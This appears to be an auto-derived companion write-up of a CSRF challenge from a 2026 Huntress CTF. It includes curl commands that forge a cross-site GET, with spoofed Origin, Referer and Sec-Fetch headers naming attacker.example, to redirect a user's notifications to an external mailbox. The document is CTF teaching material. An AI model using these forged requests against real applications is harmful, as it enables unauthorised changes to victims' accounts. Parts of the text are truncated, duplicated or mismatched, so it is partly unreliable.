# Forged With Care — Web Exploitation (challenge web-exploitation-day-09-forged-with-care), played Day 22 (2026-10-22)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A24C58CFB15C9A69`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-22/web-day-09-forged-with-care.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-22/web-day-09-forged-with-care.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

A live-target, cross-site request forgery (CSRF) challenge from the Web Exploitation lane. There is no downloadable artifact: the Game Master hands out a per-attempt live site, and the "answer" is a proof_… string the target reveals once you make it accept a state change driven from a foreign origin. We played it on the Day 22 release morning (the challenge ID carries day-09, its slot in the web schedule; the scratch solver files are named d22_… because they were written on 2026-10-22). Release was 09:00:00 ET. All three modes were banked CORRECT with zero incorrect submissions. CORRECT times are the Game Master's own (result.json → solved_by.at). The scoreboard first-blood column is from docs/retro/day-22/first-bloods.md (a player-relayed paste of the CourseStack first-blood board): Team B first-blooded all three modes in 33–62 s, so we finished roughly 4–6 minutes behind the leader (ba

## Concept

A live-target, cross-site request forgery (CSRF) challenge from the Web Exploitation lane. There is no downloadable artifact: the Game Master hands out a per-attempt live site, and the "answer" is a proof_… string the target reveals once you make it accept a state change driven from a foreign origin. We played it on the Day 22 release morning (the challenge ID carries day-09, its slot in the web schedule; the scratch solver files are named d22_… because they were written on 2026-10-22). Release was 09:00:00 ET. All three modes were banked CORRECT with zero incorrect submissions. CORRECT times are the Game Master's own (result.json → solved_by.at). The scoreboard first-blood column is from docs/retro/day-22/first-bloods.md (a player-relayed paste of the CourseStack first-blood board): Team B first-blooded all three modes in 33–62 s, so we finished roughly 4–6 minutes behind the leader (ba

## Objective

Reproduce the documented solution for Forged With Care — Web Exploitation (challenge web-exploitation-day-09-forged-with-care), played Day 22 (2026-10-22) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step A — get a session and read the app's own hints
- Step A — get a session and read the app's own hints (command 2)
- Step B — read the preferences form
- Step B — read the preferences form (command 2)

## Tools

curl, python, file, git

## Phases

### analysis: Step A — get a session and read the app's own hints

The app even ships a hint endpoint: Two things to notice: you are signed in as a non-admin user (analyst), and the sensitive action lives at a randomized feature route (/submit-cab158 in our base variant; the suffix changes per instance).

```bash
BASE='https://.2026.huntress.ctf.games'
# GET / sets the session cookie
curl -s -i "$BASE/" | grep -i set-cookie
# -> Set-Cookie: arena_session=049260995540; Path=/; samesite=lax; httponly   (12 digits, variant-specific)
```

### analysis: Step A — get a session and read the app's own hints (command 2)

The app even ships a hint endpoint: Two things to notice: you are signed in as a non-admin user (analyst), and the sensitive action lives at a randomized feature route (/submit-cab158 in our base variant; the suffix changes per instance).

```bash
curl -s "$BASE/api/clues"
# {"framework":"ASP.NET Core MVC","current_user":"analyst",
#  "feature_route":"/submit-cab158","preferences_route":"/preferences",
#  "browser_session":"established"}
```

### analysis: Step B — read the preferences form

In our base variant this returns an HTML form with: method=GET action=/submit-cab158 — the state-changing action is a GET form (the whole bug surface), a with two options: daily and an external mailbox review-4509@outside.example.invalid (the external address is variant-specific), a hidden input csrf_token whose value equals the arena_session cookie — a token that is present but, as we'll see, not actually enforced against a cross-site caller. Check current state:

```bash
curl -s "$BASE/preferences"
```

**Expected:** returns an HTML form with: method=GET action=/submit-cab158 — the state-changing action is a GET form (the whole bug surface), a with two options: daily and an external mailbox review-4509@outside.

### analysis: Step B — read the preferences form (command 2)

In our base variant this returns an HTML form with: method=GET action=/submit-cab158 — the state-changing action is a GET form (the whole bug surface), a with two options: daily and an external mailbox review-4509@outside.example.invalid (the external address is variant-specific), a hidden input csrf_token whose value equals the arena_session cookie — a token that is present but, as we'll see, not actually enforced against a cross-site caller. Check current state:

```bash
curl -s "$BASE/api/preferences"
# {"destination":"daily","changed_across_sites":false,"evidence":null}
```

**Expected:** returns an HTML form with: method=GET action=/submit-cab158 — the state-changing action is a GET form (the whole bug surface), a with two options: daily and an external mailbox review-4509@outside.

### analysis: Step C — forge the request

A plain same-site GET to the feature route changes the setting but leaves changed_across_sites:false and evidence:null — no proof. Submitting with no/invalid destination returns 422 {"error":"invalid_destination"}. The proof only appears when the server believes the request came from another site *and* the change is to the external mailbox. You tell the server it's cross-site exactly the way a real browser would when a page on attacker.example auto-submits a form at the victim app: a foreign Ori

```bash
TOK='049260995540'                               # = the arena_session value, from /preferences
DEST='review-4509@outside.example.invalid'       # the external option, URL-encode the @
curl -s -b "arena_session=$TOK" \
  -H 'Sec-Fetch-Site: cross-site' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Origin: https://attacker.example' \
  -H 'Referer: https://attacker.example/' \
  "$BASE/submit-cab158?destination=review-4509%40outside.example.invalid&csrf_token=$TOK"

# then read the evidence off the app's own state:
curl -s -b "arena_session=$TOK" "$BASE/api/preferences"
# {"destination":"review-4509@outside.example.invalid",
#  "changed_across_sites":true,"evidence":"proof_xxxxxxxx…"}
```

**Expected:** returns 422 {"error":"invalid_destination"}.

### analysis: 7. Reproduce offline

The target instances are gone (one-shot, now 410), so this cannot be re-run against a live site. To replay what we did from the saved attempt without touching a saved attempt in place (per the lane rule that tools/run.py rewrites attempt folders), copy the folder to /tmp and read the evidence there: The live exploit itself is in solvers/web/d22_csrf_solve.py (generic) and the matrix in solvers/web/d22_csrf.py ; both are GET-only and scope-locked, but there is no live target left to point them at

```bash
REPO=~/huntress-ctf
PY=$REPO/.venv/bin/python
SRC=$REPO/challenges/day-09/web-exploitation-day-09-forged-with-care
cp -R "$SRC" /tmp/forged-replay
cd /tmp/forged-replay

# 1. The app's own hints and the winning recon (base variant):
$PY -I -c "import json,base64; d=json.load(open('recon_log.json'))
for e in d:
    p=e['url'].split('.games')[-1]
    b=e.get('body'); b=base64.b64decode(b).decode('utf-8','replace') if b else ''
    print(e['status'], p[:40], b[:120].replace(chr(10),' '))"

# 2. What the shipped solver tried and why it failed (no cross-site header):
cat web_l1/proof_hunt.jsonl                       # base: stopped "no proof", where wave8
cat mastery/web_l1/proof_hunt.jsonl               # proof-1 backup, proof-2 idor, proof-3 no proof

# 3. The exact requests the shipped solver sent to the CSRF target (all secfetch=None):
$PY -I -c "import json
for e in json.load(open('mastery/web_l1/proof_hunt-proof-3.json')):
    h=e.get('request_headers',{})
    print(e['status'], e['url'].split('.games')[-1][:48], 'secfetch=', h.get('Sec-Fetch-Site'))"

# 4. What we submitted and the judge's verdict (per mode):
cat verdicts.jsonl time_trial/verdicts.jsonl mastery/verdicts.jsonl
```

## Lessons Learned

- The shipped generic web solver can't do CSRF. proof_hunt.py burned its full wave ladder
- Instances are one-shot. By the time a second agent/helper probed the already-solved targets, every
- Mastery is heterogeneous. Assuming all three Mastery targets were CSRF would have wasted the forge on the
- What to check first next time: GET / for the session cookie, GET /api/clues for feature_route, then

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-22/web-day-09-forged-with-care.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-22/web-day-09-forged-with-care.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
